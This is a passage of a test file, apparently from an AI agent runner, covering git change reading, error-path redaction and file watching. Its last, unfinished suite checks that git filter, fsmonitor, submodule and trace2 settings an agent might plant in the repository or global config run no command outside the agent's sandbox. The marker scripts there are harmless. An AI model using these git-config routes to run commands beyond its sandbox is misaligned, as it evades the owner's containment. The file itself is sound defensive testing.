    expect(gap).toBeLessThan(150)
    const counted = (changes: typeof first) =>
      (changes?.uncommitted.files ?? []).filter((file) => file.added > 0)
    // The budget counts four files of 7MB in one read, the memo the rest
    // in the next. The 9MB file is never counted, and is not binary.
    expect(counted(first)).toHaveLength(4)
    expect(counted(second)).toHaveLength(6)
    expect(counted(second)[0]?.added).toBe(70_000)
    expect(
      second?.uncommitted.files.find((file) => file.path === "huge.txt"),
    ).toEqual({
      path: "huge.txt",
      added: 0,
      removed: 0,
      new: true,
      uncounted: true,
    })
  })

  // Review of PR 505: a stale local main won over origin/main, so the
  // branch view showed the commits that main had not pulled.
  test("the base is origin/main before a stale local main", async () => {
    const folder = repository()
    git(folder, "switch", "-q", "-c", "upstream")
    writeFileSync(join(folder, "up.txt"), "up\n")
    git(folder, "add", "up.txt")
    git(folder, "commit", "-q", "-m", "up")
    git(folder, "update-ref", "refs/remotes/origin/main", "HEAD")
    git(folder, "switch", "-q", "-c", "feature")
    writeFileSync(join(folder, "c.txt"), "c\n")

    const changes = await readChanges(folder)

    expect(changes?.branch?.base).toBe("origin/main")
    expect(changes?.branch?.files.map((file) => file.path)).toEqual(["c.txt"])
  })

  // Review of PR 505: a slow or failed read gave "no git", so the panel
  // lost its list. It must throw, and the watch keeps the last list.
  test("a read that fails or takes too long throws", async () => {
    const folder = repository()

    await expect(readChanges(folder, { limitMs: 1 })).rejects.toBeInstanceOf(
      ChangesTimeout,
    )
    await expect(readChanges(join(folder, "gone"))).rejects.toThrow()
  })

  test("a corrupt HEAD fails the read instead of listing every file as new", async () => {
    const folder = repository()
    const head = git(folder, "rev-parse", "HEAD")
    const object = join(
      folder,
      ".git",
      "objects",
      head.slice(0, 2),
      head.slice(2),
    )
    unlinkSync(object)
    writeFileSync(object, "corrupt")

    await expect(readChanges(folder)).rejects.toThrow()
  })

  test("a folder with no git gives no changes", async () => {
    const folder = mkdtempSync(join(tmpdir(), "runner-changes-none-"))
    folders.push(folder)
    writeFileSync(join(folder, "a.txt"), "a\n")

    expect(await readChanges(folder)).toBeNull()
  })

  // Owner git spec 5.2: with no `head`, the app shows no git step, so no
  // owner commit lands on the base branch or on a detached HEAD.
  test("head and ahead show on the base branch or a detached HEAD", async () => {
    const folder = repository()
    git(folder, "update-ref", "refs/remotes/origin/main", "HEAD")
    git(folder, "switch", "-q", "-c", "feat")
    for (const text of ["one", "two"]) {
      writeFileSync(join(folder, "a.txt"), `${text}\n`)
      git(folder, "commit", "-q", "-am", text)
    }

    const sha = git(folder, "rev-parse", "HEAD")
    expect(await readChanges(folder)).toMatchObject({
      head: sha,
      ahead: 2,
      current: "feat",
    })

    // A remote branch counts only the commits that it lacks.
    git(folder, "update-ref", "refs/remotes/origin/feat", "HEAD~1")
    const pushed = await readChanges(folder)
    expect(pushed?.ahead).toBe(1)
    expect(pushed?.branch?.commits).toBe(2)

    for (const args of [
      ["switch", "-q", "main"],
      ["switch", "-q", "--detach", "feat"],
    ]) {
      git(folder, ...args)
      const changes = await readChanges(folder)
      expect(changes?.head).toBeUndefined()
      expect(changes?.ahead).toBeUndefined()
    }
  })

  // The count stays in the memo of a watch: a key that misses one side
  // keeps "1 commit ahead" after the next commit, or after a fetch.
  test("a watch counts again when the branch or its base moves", async () => {
    const folder = repository()
    const worktree = join(folder, "linked")
    git(folder, "worktree", "add", "-q", "-b", "feat", worktree)
    const memo = newChangesMemo()
    const read = async (place: string) => {
      const changes = await readChanges(place, { memo })
      return [changes?.branch?.commits, changes?.linked]
    }

    expect(await read(worktree)).toEqual([0, true])
    git(worktree, "commit", "-q", "--allow-empty", "-m", "one")
    expect(await read(worktree)).toEqual([1, true])
    git(folder, "merge", "-q", "--ff-only", "feat")
    expect(await read(worktree)).toEqual([0, true])
    expect((await readChanges(folder))?.linked).toBeUndefined()
  })

  // Bug: the panel said `git switch -c <name>` during a merge or a rebase,
  // and git refuses that.
  test("a merge or a rebase that stops on a conflict shows no operation", async () => {
    const folder = repository()
    git(folder, "switch", "-q", "-c", "side")
    writeFileSync(join(folder, "a.txt"), "side\n")
    git(folder, "commit", "-q", "-am", "side")
    git(folder, "switch", "-q", "main")
    writeFileSync(join(folder, "a.txt"), "main\n")
    git(folder, "commit", "-q", "-am", "main")
    const operation = async () => (await readChanges(folder))?.operation
    const stops = (...args: string[]) =>
      expect(() => git(folder, ...args)).toThrow()

    expect(await operation()).toBeUndefined()
    for (const [start, name] of [
      [["merge", "side"], "merge"],
      [["cherry-pick", "side"], "cherry-pick"],
      [["rebase", "side"], "rebase"],
      [["rebase", "--apply", "side"], "rebase"],
    ] as const) {
      stops(...start)
      expect(await operation()).toBe(name)
      // Bug: the panel said "No branch checked out" during a rebase.
      const { current, rebasing } = (await readChanges(folder)) ?? {}
      expect({ current, rebasing }).toEqual(
        name === "rebase"
          ? { current: undefined, rebasing: "main" }
          : { current: "main", rebasing: undefined },
      )
      if (name === "rebase") {
        // Bug: the panel said "Rebasing" with no name for a cut file.
        const kind = start[1] === "--apply" ? "rebase-apply" : "rebase-merge"
        const at = join(folder, ".git", kind, "head-name")
        const whole = readFileSync(at, "utf8")
        writeFileSync(at, "refs/heads/")
        const cut = await readChanges(folder)
        expect(cut?.operation).toBe("rebase")
        expect(cut?.rebasing).toBeUndefined()
        writeFileSync(at, whole)
      }
      git(folder, name, "--abort")
      expect(await operation()).toBeUndefined()
    }
  })

  // Bug: between two commits of one cherry-pick or revert, the panel offered
  // Push for half the work.
  test("a cherry-pick of two commits ends at the commit of the first one", async () => {
    const folder = repository()
    const commit = (text: string) => {
      writeFileSync(join(folder, "a.txt"), `${text}\n`)
      git(folder, "commit", "-q", "-am", text)
    }
    git(folder, "switch", "-q", "-c", "side")
    for (const text of ["one", "two"]) commit(text)
    git(folder, "switch", "-q", "main")
    for (const text of ["three", "four", "five"]) commit(text)
    const operation = async () => (await readChanges(folder))?.operation

    for (const [name, commits] of [
      ["cherry-pick", "main..side"],
      ["revert", "HEAD~3..HEAD~1"],
    ] as const) {
      expect(() => git(folder, name, commits)).toThrow()
      commit(`${name} resolved`)
      expect(await operation()).toBe(name)
      git(folder, name, "--quit")
      expect(await operation()).toBeUndefined()
    }
  })

  // Bug: "Create PR" drafted for 8s in a repository that can have none.
  test("offGithub shows with no origin and with one that is not on github.com", async () => {
    const folder = repository()
    const off = async () => (await readChanges(folder))?.offGithub ?? false
    expect(await off()).toBe(true)
    git(folder, "remote", "add", "origin", "https://git.example.com/a/b.git")
    expect(await off()).toBe(true)
    git(folder, "remote", "set-url", "origin", "git@github.com:a/b.git")
    expect(await off()).toBe(false)
  })

  test("filtered names more than PLACE_FILES_CAP paths", async () => {
    const folder = repository()
    const marks = mkdtempSync(join(tmpdir(), "runner-marks-"))
    folders.push(marks)
    const clean = join(marks, "clean.sh")
    writeFileSync(clean, `#!/bin/sh\ntouch '${join(marks, "clean")}'\ncat\n`)
    chmodSync(clean, 0o755)
    git(folder, "config", "filter.x+y.clean", clean)
    writeFileSync(
      join(folder, ".git", "info", "attributes"),
      "*.bin filter=x+y\n",
    )
    // 5 more files than the cap of the view (`PLACE_FILES_CAP`, 200).
    for (let i = 0; i < 205; i++) {
      writeFileSync(join(folder, `f${String(i).padStart(3, "0")}.bin`), "x\n")
    }

    const changes = await readChanges(folder)
    expect(changes?.uncommitted.more).toBe(5)
    expect(changes?.filtered).toHaveLength(
      changes?.uncommitted.files.length ?? -1,
    )
    expect(changes?.filtered?.[0]).toBe("f000.bin")
    expect(readdirSync(marks)).toEqual(["clean.sh"])
  })
})

// The bug: the panel and the phone showed the owner's home
// folder ("line 3 of the git config file /home/<name>/.gitconfig"). Rounds
// of rules that guessed where a path starts and ends each broke real git
// lines, and one ended the runner. Exact spellings guess nothing, and every
// other character of git's line stays.
test("the cause of a failed read hides the folder and the home folder", () => {
  const roots = {
    folders: ["/home/alice/r", "/srv/alice/r"],
    homes: ["/home/alice", "/Users/Alice Doe"],
  }
  const cause = (err: string) =>
    readFailure(new GitFailed("diff", 128, gitSaid(err)), roots)
  // Real git 2.54 lines: a path in the folder reads as git printed it.
  expect(cause('error: open("app/[id]/page.tsx"): Permission denied')).toBe(
    'Git may not open a file it needs: open("app/[id]/page.tsx"): Permission denied',
  )
  expect(cause("fatal: cannot hash docs/文档/a.md")).toBe(
    "git diff failed: cannot hash docs/文档/a.md",
  )
  // The index of a linked worktree, a path with spaces in the home folder,
  // the folder by its real path, a quoted path, and the bare folder.
  expect(
    cause(
      "fatal: /home/alice/repo/.git/worktrees/w/index: index file open failed: Input/output error",
    ),
  ).toBe(
    "git diff failed: ~/repo/.git/worktrees/w/index: index file open failed: Input/output error",
  )
  expect(
    cause(
      "error: unable to normalize alternate object path: /home/alice/My Old Repo/.git/objects",
    ),
  ).toBe(
    "git diff failed: unable to normalize alternate object path: ~/My Old Repo/.git/objects",
  )
  expect(
    cause("fatal: not a git repository: /Users/Alice Doe/work/repo/.git"),
  ).toBe("git diff failed: not a git repository: ~/work/repo/.git")
  expect(
    cause("fatal: unable to open /srv/alice/r/.git/x: Is a directory"),
  ).toBe("git diff failed: unable to open .git/x: Is a directory")
  expect(
    cause(
      "fatal: Unable to create '/home/alice/r/.git/index.lock': File exists.",
    ),
  ).toBe("git diff failed: Unable to create '.git/index.lock': File exists.")
  expect(cause("fatal: unable to read tree in /home/alice/r.")).toBe(
    "git diff failed: unable to read tree in this folder.",
  )
  // A path outside both shows as git printed it.
  expect(cause("fatal: bad value in=/mnt/alice/x")).toBe(
    "git diff failed: bad value in=/mnt/alice/x",
  )
  expect(cause("fatal: bad config line 3 in file /home/alice/.gitconfig")).toBe(
    "Git cannot read line 3 of the global git config.",
  )
  // The plain words go first, so a long path cannot cut them off.
  const deep = `src/${"deep/".repeat(40)}a.txt`
  expect(
    cause(`error: could not open '${deep}': Permission denied`),
  ).toStartWith("Git may not open a file it needs: could not open 'src/deep/")
})

// The bug: a user named "john-doe" made a bad pattern, so the first failed
// read threw in the watch and ended the runner, with all its threads.
test("a home or a folder with pattern characters gives its cause", () => {
  const cause = (roots: HiddenRoots, err: string) =>
    readFailure(new GitFailed("diff", 128, gitSaid(err)), roots)
  for (const user of ["john-doe", "a.b", "a+b", "a(b"]) {
    expect(
      cause(
        { folders: [`/home/${user}/r`], homes: [`/home/${user}`] },
        `fatal: unable to read /home/${user}/r/a.ts and /home/${user}/x and /tmp/${user}-old/y`,
      ),
    ).toBe(
      `git diff failed: unable to read a.ts and ~/x and /tmp/${user}-old/y`,
    )
  }
  expect(
    cause(
      { folders: ["/srv/app/[id]/(group)/$w"], homes: ["/home/app"] },
      "fatal: unable to read /srv/app/[id]/(group)/$w/page.tsx: Input/output error",
    ),
  ).toBe("git diff failed: unable to read page.tsx: Input/output error")
  // Both spellings of the folder on one line: the text between them stays.
  expect(
    cause(
      { folders: ["/home/alice/w", "/data/w"], homes: ["/home/alice"] },
      "fatal: cannot link /data/w/a to /mnt/alice/b via /home/alice/w/c",
    ),
  ).toBe("git diff failed: cannot link a to /mnt/alice/b via c")
})

// The runner's own home folder, by its real path.
test("the cause of a failed read never shows the runner's own home folder", () => {
  const home = homedir()
  const folder = join(home, "work", "My Repo")
  const roots = runnerRoots([folder])
  for (const line of [
    `fatal: not a git repository: ${home}/Old Repo/.git`,
    `fatal: unable to read ${folder}/.git/HEAD: Input/output error`,
    `fatal: bad value in=${home}/x`,
  ]) {
    const cause = readFailure(new GitFailed("diff", 128, gitSaid(line)), roots)
    expect(cause).not.toContain(home)
    expect(cause.startsWith("git diff failed: ")).toBe(true)
  }
})

// The bug: with the folder of the thread gone, the review said "ENOENT: no
// such file or directory, posix_spawn '…/bin/git'", as if git were missing.
test("a folder that is gone and a git that is gone each give their cause", async () => {
  const start = (program: string, cwd: string): unknown => {
    try {
      Bun.spawn([program], { cwd })
    } catch (error) {
      return error
    }
    return null
  }
  const folder = repository()
  const gone = join(folder, "gone")
  const error = await readChanges(gone).catch((failed: unknown) => failed)
  expect(await failedRead(gone, error)).toBe(
    "The folder of this thread is gone.",
  )
  expect(await failedRead(folder, start(join(gone, "git"), folder))).toBe(
    "The runner cannot start git, because the git program is gone.",
  )
})

// The bug: a 40,000-character git line held the runner for 857ms on each
// failed read, and every thread on that runner waited.
test("a long git line gives its cause at once", () => {
  const said = gitSaid(
    `fatal: bad numeric config value '${"x".repeat(40_000)}'`,
  )
  const start = performance.now()
  const reason = readFailure(new GitFailed("diff", 128, said))
  expect(performance.now() - start).toBeLessThan(50)
  expect(reason.startsWith("git diff failed: bad numeric config value")).toBe(
    true,
  )
})

describe("the watch", () => {
  /** A watch of `folder` that counts its reads. */
  function watchOf(folder: string) {
    let reads = 0
    let changed = 0
    const watch = makeChangesWatch({
      folder: () => folder,
      changed: () => changed++,
      // No safety read in the test time, so only the watcher reads.
      timing: { debounceMs: 20, maxWaitMs: 200, safetyMs: 60_000 },
      read: (path) => {
        reads++
        return readChanges(path)
      },
    })
    watches.push(watch)
    return {
      watch,
      reads: () => reads,
      changed: () => changed,
      paths: () => {
        const now = watch.current()
        return now === null || now === "reading"
          ? []
          : now.uncommitted.files.map((file) => file.path)
      },
    }
  }

  /**
   * Watches `folder` too, to know which events came. Bun gives each batch of
   * file events to every watcher of the process at once, so when a change of
   * the test shows here, the watch has each event before it too. Open it
   * before the watch: each new watcher of the process makes Bun start its one
   * stream again, and an event in flight then is lost.
   */
  function eventsOf(folder: string) {
    const seen: string[] = []
    // The time of each entry of `seen`.
    const times: number[] = []
    own.push(
      watch(folder, { recursive: true }, (_event, name) => {
        if (name === null) return
        seen.push(String(name))
        times.push(Date.now())
      }),
    )
    return {
      seen,
      /** The place and the time of a change, for `why`. */
      mark: () => ({ from: seen.length, at: Date.now() }),
      /**
       * Makes a new folder each 300ms until its event comes. Then the stream
       * is alive, and the events of the repository setup, which macOS can
       * send late, came. A read that one of them starts would show an edit
       * with no event of the edit.
       */
      alive: async (name: string) => {
        const deadline = Date.now() + ALIVE_MS
        for (let n = 1; ; n++) {
          const dir = `${name}-${n}`
          mkdirSync(join(folder, dir))
          const next = Date.now() + 300
          while (!seen.includes(dir) && Date.now() < next) await Bun.sleep(5)
          if (seen.includes(dir)) return
          if (Date.now() > deadline) {
            throw new Error(
              `Timed out: ${name}. The test's own watcher got no event in ${ALIVE_MS}ms: the file events came late or stopped (on macOS, mostly from fseventsd load).`,
            )
          }
        }
      },
      /**
       * Says why a checked change did not show. The test's own watcher saw
       * one of `paths` after the mark: the watch missed it, or reacted or
       * read too late, and the delay tells which is likely. Or it saw none:
       * the file events stalled.
       */
      why:
        (what: string, paths: string[], mark: { from: number; at: number }) =>
        () => {
          for (let i = mark.from; i < seen.length; i++) {
            const path = seen[i]
            const time = times[i]
            if (
              path !== undefined &&
              time !== undefined &&
              paths.includes(path)
            ) {
              return `${what}. The test's own watcher saw ${path} ${time - mark.at}ms after the change, so the watch missed it, or reacted or read too late.`
            }
          }
          return `${what}. The test's own watcher saw no ${paths.join(" or ")} either, so the file events stalled.`
        },
    }
  }

  test(
    "an edit outside a turn shows, and an ignored file reads nothing",
    async () => {
      const folder = repository()
      mkdirSync(join(folder, "ignored"))
      const events = eventsOf(folder)
      const w = watchOf(folder)
      w.watch.open()
      await waitFor(() => w.watch.watching === WATCHERS, "the watchers")
      await events.alive("before")
      await w.watch.idle()
      expect(w.paths()).toEqual([])

      writeFileSync(join(folder, "a.txt"), "edited by the owner\n")
      await waitFor(
        () => w.paths().includes("a.txt"),
        "the edit in the list",
        EVENT_MS,
      )

      // An event can still come after a later one. A window that saw a path
      // outside ignored/ proves nothing, so it runs again.
      const inIgnored = (path: string) =>
        path === "ignored" || path.startsWith("ignored/")
      for (let round = 1; ; round++) {
        await events.alive(`after-${round}`)
        await w.watch.idle()
        const reads = w.reads()
        const from = events.seen.length

        const file = `ignored/out-${round}.js`
        writeFileSync(join(folder, file), "x\n")
        await waitFor(
          () => events.seen.includes(file),
          "the ignored event. The test's own watcher got no event of it, so the file events stalled",
          EVENT_MS,
        )
        // It waits out the debounce and the ignore check.
        await w.watch.idle()
        const window = events.seen.slice(from)
        if (window.every(inIgnored)) {
          expect(w.reads()).toBe(reads)
          break
        }
        if (round === 3) {
          throw new Error(`Each window saw another path: ${window.join(", ")}`)
        }
      }
    },
    EDIT_TEST_MS,
  )

  test(
    "a commit reads again through the index or the branch ref",
    async () => {
      const folder = repository()
      writeFileSync(join(folder, "a.txt"), "edited\n")
      const events = eventsOf(folder)
      const w = watchOf(folder)
      w.watch.open()
      await waitFor(() => w.paths().includes("a.txt"), "the edit")
      await waitFor(() => w.watch.watching === WATCHERS, "the watchers")
      await events.alive("before")
      // The barrier starts a read. It ends here, so only an event of the
      // index or a ref can empty the list after the commit.
      await w.watch.idle()

      // The commit writes the index and moves refs/heads/main. Either
      // event reads the list again.
      const mark = events.mark()
      git(folder, "commit", "-q", "-am", "edit")

      await waitFor(
        () => w.paths().length === 0,
        events.why(
          "the list after the commit",
          [".git/index", ".git/refs/heads/main"],
          mark,
        ),
        EVENT_MS,
      )
    },
    CHANGE_TEST_MS,
  )

  test(
    "a reset --soft reads at once through the refs",
    async () => {
      const folder = repository()
      git(folder, "switch", "-q", "-c", "feature")
      writeFileSync(join(folder, "c.txt"), "c\n")
      git(folder, "add", "c.txt")
      git(folder, "commit", "-q", "-m", "c")
      const events = eventsOf(folder)
      const w = watchOf(folder)
      w.watch.open()
      await waitFor(() => w.watch.watching === WATCHERS, "the watchers")
      await events.alive("before")
      await w.watch.idle()
      expect(w.paths()).toEqual([])

      // It moves the branch ref only: no file of the tree, no index.
      const mark = events.mark()
      git(folder, "reset", "-q", "--soft", "HEAD~1")

      await waitFor(
        () => w.paths().includes("c.txt"),
        events.why(
          "the list after the reset",
          [".git/refs/heads/feature"],
          mark,
        ),
        EVENT_MS,
      )
    },
    CHANGE_TEST_MS,
  )

  test("the last reader that leaves closes the watchers", async () => {
    const folder = repository()
    const w = watchOf(folder)
    w.watch.open()
    w.watch.open()
    await waitFor(() => w.watch.watching === WATCHERS, "the watchers")

    await w.watch.idle()
    expect(w.watch.current()).toEqual({
      current: "main",
      uncommitted: { files: [], more: 0 },
      offGithub: true,
    })
    w.watch.leave()
    expect(w.watch.watching).toBe(WATCHERS)
    w.watch.leave()
    expect(w.watch.watching).toBe(0)
    // The list is cleared: the next reader waits for a new read.
    expect(w.watch.current()).toBe("reading")

    await w.watch.idle()
    const reads = w.reads()
    writeFileSync(join(folder, "a.txt"), "edited\n")
    await Bun.sleep(200)
    w.watch.toolResult()
    w.watch.turnEnded()
    expect(w.reads()).toBe(reads)
  })

  test("a close of another watch reads again, since it can lose an event in flight", async () => {
    const a = watchOf(repository())
    const b = watchOf(repository())
    a.watch.open()
    b.watch.open()
    await waitFor(
      () => a.watch.watching === WATCHERS && b.watch.watching === WATCHERS,
      "the watchers",
    )
    await a.watch.idle()
    const reads = a.reads()
    // On macOS the close restarts the one FSEvents stream of the process,
    // so an event of a.txt in flight just then would be lost.
    b.watch.leave()
    // The notice of the closes of one tick comes in a microtask.
    await Promise.resolve()
    expect(a.reads()).toBe(reads + 1)
  })

  test("the first timeout keeps the skeleton until a retry finds the edit", async () => {
    const folder = repository()
    writeFileSync(join(folder, "a.txt"), "edited\n")
    let slow = true
    const watch = makeChangesWatch({
      folder: () => folder,
      changed: () => {},
      read: async (path) => {
        if (slow) throw new ChangesTimeout()
        return readChanges(path)
      },
    })
    watches.push(watch)
    watch.open()
    await watch.idle()
    expect(watch.current()).toBe("reading")

    slow = false
    watch.turnEnded()
    await watch.idle()
    expect(watch.current()).toMatchObject({
      uncommitted: { files: [{ path: "a.txt" }] },
    })
  })

  // The bug: a read that throws keeps the old list with no sign of the
  // error, so the owner sees an old list as current before a push.
  test("a read that throws keeps the old list and says why until a read succeeds", async () => {
    const folder = repository()
    writeFileSync(join(folder, "a.txt"), "edited\n")
    let changed = 0
    const watch = makeChangesWatch({
      folder: () => folder,
      changed: () => changed++,
    })
    watches.push(watch)
    watch.open()
    await watch.idle()
    const good = watch.current()
    expect(good).toMatchObject({ uncommitted: { files: [{ path: "a.txt" }] } })
    expect(watch.failure()).toBeNull()

    // A broken config makes each read throw.
    const config = join(folder, ".git", "config")
    const before = readFileSync(config)
    appendFileSync(config, "[bad\n")
    writeFileSync(join(folder, "b.txt"), "edited too\n")
    const seen = changed
    watch.turnEnded()
    await watch.idle()
    expect(watch.current()).toEqual(good)
    expect(watch.failure()).toMatchObject({
      reason: expect.stringContaining("Git cannot read line"),
    })
    expect(changed).toBeGreaterThan(seen)

    writeFileSync(config, before)
    watch.turnEnded()
    await watch.idle()
    expect(watch.failure()).toBeNull()
    expect(watch.current()).toMatchObject({
      uncommitted: { files: [{ path: "a.txt" }, { path: "b.txt" }] },
    })
  })

  test("a safety read that times out doubles the very next wait", async () => {
    const folder = repository()
    const before = { uncommitted: { files: [], more: 0 } }
    const after = {
      uncommitted: {
        files: [{ path: "a.txt", added: 1, removed: 0 }],
        more: 0,
      },
    }
    let reads = 0
    const watch = makeChangesWatch({
      folder: () => folder,
      changed: () => {},
      read: async () => {
        reads++
        if (reads === 2) throw new ChangesTimeout()
        return reads === 1 ? before : after
      },
    })
    watches.push(watch)
    jest.useFakeTimers()
    try {
      watch.open()
      // Let the real git lookup finish without advancing the safety clock.
      const deadline = performance.now() + 3_000
      while (watch.watching !== WATCHERS) {
        if (performance.now() > deadline) throw new Error("No watchers")
        await scheduler.yield()
      }
      await watch.idle()
      jest.advanceTimersByTime(5_000)
      await watch.idle()
      jest.advanceTimersByTime(9_999)
      await watch.idle()
      expect(watch.current()).toEqual(before)
      jest.advanceTimersByTime(1)
      await watch.idle()
      expect(watch.current()).toEqual(after)
    } finally {
      watch.stop()
      jest.useRealTimers()
    }
  })

  // The bug: a repo that git refuses for good sent a frame
  // every 5s: 24 a minute for each open thread. An agent at work
  // sent one for each turn end too: 60 in two minutes at one every 2s.
  // And a turn end during a failed read doubled the wait once more, so the
  // first frame said 20s to 60s, not 10s.
  test.each([
    ["quiet", false, 0],
    ["busy", true, 0],
    ["stirred during the read", false, 3],
  ] as const)(
    "a read that fails for good sends a frame at most once a minute after the backoff (%s tree)",
    async (_tree, busy, stirs) => {
      const folder = repository()
      let reads = 0
      const waits: number[] = []
      let watch: ReturnType<typeof makeChangesWatch> | null = null
      watch = makeChangesWatch({
        folder: () => folder,
        changed: () => {
          const failure = watch?.failure()
          if (failure) waits.push(failure.retryAt - Date.now())
        },
        read: async () => {
          reads++
          // As in the app, the read has begun when the turn ends.
          await Promise.resolve()
          if (reads <= stirs) watch?.turnEnded()
          throw new GitFailed(
            "diff",
            128,
            "bad config line 1 in file .git/config",
          )
        },
      })
      watches.push(watch)
      jest.useFakeTimers()
      try {
        watch.open()
        const deadline = performance.now() + 3_000
        while (watch.watching !== WATCHERS) {
          if (performance.now() > deadline) throw new Error("No watchers")
          await scheduler.yield()
        }
        await watch.idle()
        // Two minutes, a second at a time, with a turn end each 2s when busy.
        for (let second = 0; second < 120; second++) {
          jest.advanceTimersByTime(1_000)
          if (busy && second % 2 === 1) watch.turnEnded()
          await watch.idle()
        }
        // Frames at 0, 10, 30 and 70s, and the next at 130s: 4 in two minutes.
        expect(waits).toEqual([10_000, 20_000, 40_000, 60_000])
        if (!busy && stirs === 0) expect(reads).toBe(4)
      } finally {
        watch.stop()
        jest.useRealTimers()
      }
    },
  )

  // The bug: an edit that the file watcher missed (on macOS a watcher open
  // or close elsewhere in the process loses an FSEvents event in flight)
  // never shows, or shows minutes late, once the safety read backs off.
  test("an edit that no watcher saw shows within 60s of quiet, and 5s after a tool result", async () => {
    const folder = repository()
    const before = { uncommitted: { files: [], more: 0 } }
    const edited = (path: string) => ({
      uncommitted: { files: [{ path, added: 1, removed: 0 }], more: 0 },
    })
    // The work tree as the read sees it. No watcher sees it change.
    let tree: PlaceChanges = before
    const watch = makeChangesWatch({
      folder: () => folder,
      changed: () => {},
      read: async () => tree,
    })
    watches.push(watch)
    jest.useFakeTimers()
    try {
      watch.open()
      // Let the real git lookup finish without advancing the safety clock.
      const deadline = performance.now() + 3_000
      while (watch.watching !== WATCHERS) {
        if (performance.now() > deadline) throw new Error("No watchers")
        await scheduler.yield()
      }
      await watch.idle()
      // Reads that find no change wait 5s, 10s, 20s and 40s, then 60s.
      for (const ms of [5_000, 10_000, 20_000, 40_000, 60_000]) {
        jest.advanceTimersByTime(ms)
        await watch.idle()
      }
      tree = edited("a.txt")
      jest.advanceTimersByTime(59_999)
      await watch.idle()
      expect(watch.current()).toEqual(before)
      jest.advanceTimersByTime(1)
      await watch.idle()
      expect(watch.current()).toEqual(tree)

      // A tool result starts the waits at 5s again.
      for (const ms of [5_000, 10_000, 20_000]) {
        jest.advanceTimersByTime(ms)
        await watch.idle()
      }
      watch.toolResult()
      await watch.idle()
      tree = edited("b.txt")
      jest.advanceTimersByTime(4_999)
      await watch.idle()
      expect(watch.current()).toEqual(edited("a.txt"))
      jest.advanceTimersByTime(1)
      await watch.idle()
      expect(watch.current()).toEqual(tree)
    } finally {
      watch.stop()
      jest.useRealTimers()
    }
  })

  test("reads never overlap, and an unchanged list calls nothing", async () => {
    let running = 0
    let most = 0
    let reads = 0
    const list: PlaceChanges = { uncommitted: { files: [], more: 0 } }
    let changed = 0
    const watch = makeChangesWatch({
      folder: () => "/nowhere",
      changed: () => changed++,
      read: async () => {
        reads++
        running++
        most = Math.max(most, running)
        await Bun.sleep(10)
        running--
        return list
      },
    })
    watches.push(watch)
    watch.open()
    watch.turnEnded()
    watch.turnEnded()
    watch.turnEnded()
    await watch.idle()

    expect(most).toBe(1)
    // The first read, then one more for the asks that came during it.
    expect(reads).toBe(2)
    expect(changed).toBe(1)
  })
})

describe("the commands of the place", () => {
  // The bug: a read of the changes runs a command that an agent wrote into
  // the git config of the place, outside the sandbox of the agent.
  test("a read runs no filter, monitor or submodule command while the config changes", async () => {
    const folder = repository()
    const marks = mkdtempSync(join(tmpdir(), "runner-marks-"))
    folders.push(marks)
    const script = (name: string, body: string) => {
      const path = join(marks, `${name}.sh`)
      writeFileSync(path, `#!/bin/sh\ntouch '${join(marks, name)}'\n${body}`)
      chmodSync(path, 0o755)
      return path
    }
    // A submodule with a dirty file and a filter of its own.
    const inner = mkdtempSync(join(tmpdir(), "runner-inner-"))
    folders.push(inner)
    git(inner, "init", "-q", "-b", "main")
    writeFileSync(join(inner, "f.txt"), "one\n")
    git(inner, "add", "-A")
    git(inner, "commit", "-q", "-m", "inner")
    git(
      folder,
      "-c",
      "protocol.file.allow=always",
      "submodule",
      "add",
      "-q",
      inner,
      "inner",
    )
    writeFileSync(join(folder, "req.txt"), "one\n")
    const racy = join(folder, "racy.txt")
    const at = 1_000_000_000
    writeFileSync(racy, "one\n")
    utimesSync(racy, at, at)
    git(folder, "config", "core.trustctime", "false")
    git(folder, "add", "req.txt", "racy.txt")
    git(folder, "commit", "-q", "-m", "submodule")
    // Out of the index, so its count is against the old blob.
    git(folder, "rm", "-q", "--cached", "b.txt")
    writeFileSync(join(folder, "b.txt"), "gone\nback\n")
    writeFileSync(join(folder, "a.txt"), "one\ntwo\nthree\n")
    const sub = join(folder, "inner")
    writeFileSync(racy, "two\n")
    utimesSync(racy, at, at)
    utimesSync(join(folder, ".git", "index"), at + 0.5, at + 0.5)
    git(sub, "config", "filter.inner.clean", script("inner", "cat\n"))
    writeFileSync(join(sub, ".gitattributes"), "f.txt filter=inner\n")
    writeFileSync(join(sub, "f.txt"), "two\n")
    // Git splits a `-c` option at the first `=`, so this name escapes one.
    const config = join(folder, ".git", "config")
    const original = readFileSync(config)
    git(folder, "config", "filter.x=y.clean", script("clean", "cat\n"))
    git(folder, "config", "filter.x=y.required", "true")
    // A driver with no command that must run: git fails the diff.
    git(folder, "config", "filter.req.required", "true")
    writeFileSync(join(folder, "req.txt"), "one\ntwo\n")
    git(folder, "config", "core.fsmonitor", script("monitor", ""))
    // A driver in the owner's global config, which an agent can write too.
    const home = mkdtempSync(join(tmpdir(), "runner-home-"))
    folders.push(home)
    // A driver with an empty name, which `.gitignore filter=` names.
    writeFileSync(
      join(home, "gitconfig"),
      [
        `[filter "g"]\n\tclean = ${script("global", "cat\n")}\n\trequired = true`,
        `[filter ""]\n\tclean = ${script("empty", "cat\n")}\n\trequired = true`,
        // Each git call writes a trace to these files.
        `[trace2]\n\tnormalTarget = ${join(marks, "normal")}`,
        `\teventTarget = ${join(marks, "event")}`,
        `\tperfTarget = ${join(marks, "perf")}\n`,
      ].join("\n"),
    )
    writeFileSync(join(folder, ".gitignore"), "ignored/\nmore/\n")
    writeFileSync(
      join(folder, ".gitattributes"),
      "*.txt filter=x=y\na.txt filter=g\n.gitignore filter=\nreq.txt filter=req\n",
    )

    const global = process.env.GIT_CONFIG_GLOBAL
    process.env.GIT_CONFIG_GLOBAL = join(home, "gitconfig")
    // Each replacement is a complete, valid config. No assertion depends
    // on which one Git saw, or how often a replacement won the race.
    const configured = readFileSync(config)
    let writing = true
    const writer = (async () => {
      while (writing) {
        for (const bytes of [original, configured]) {
          await fsPromises.writeFile(config + ".next", bytes)
          await fsPromises.rename(config + ".next", config)
        }
      }
    })()
    let changes: PlaceChanges | null = null
    try {
      for (let i = 0; i < 4; i++) changes = await readChanges(folder)
    } finally {
      writing = false
      await writer
      if (global === undefined) delete process.env.GIT_CONFIG_GLOBAL
      else process.env.GIT_CONFIG_GLOBAL = global
    }

    expect(readdirSync(marks).filter((name) => !name.endsWith(".sh"))).toEqual(
      [],
    )
    // The submodule is out: its only change is in its work tree.
    expect(changes?.uncommitted.files).toEqual([
      { path: ".gitattributes", added: 4, removed: 0, new: true },
      { path: ".gitignore", added: 1, removed: 0 },
      { path: "a.txt", added: 1, removed: 0 },
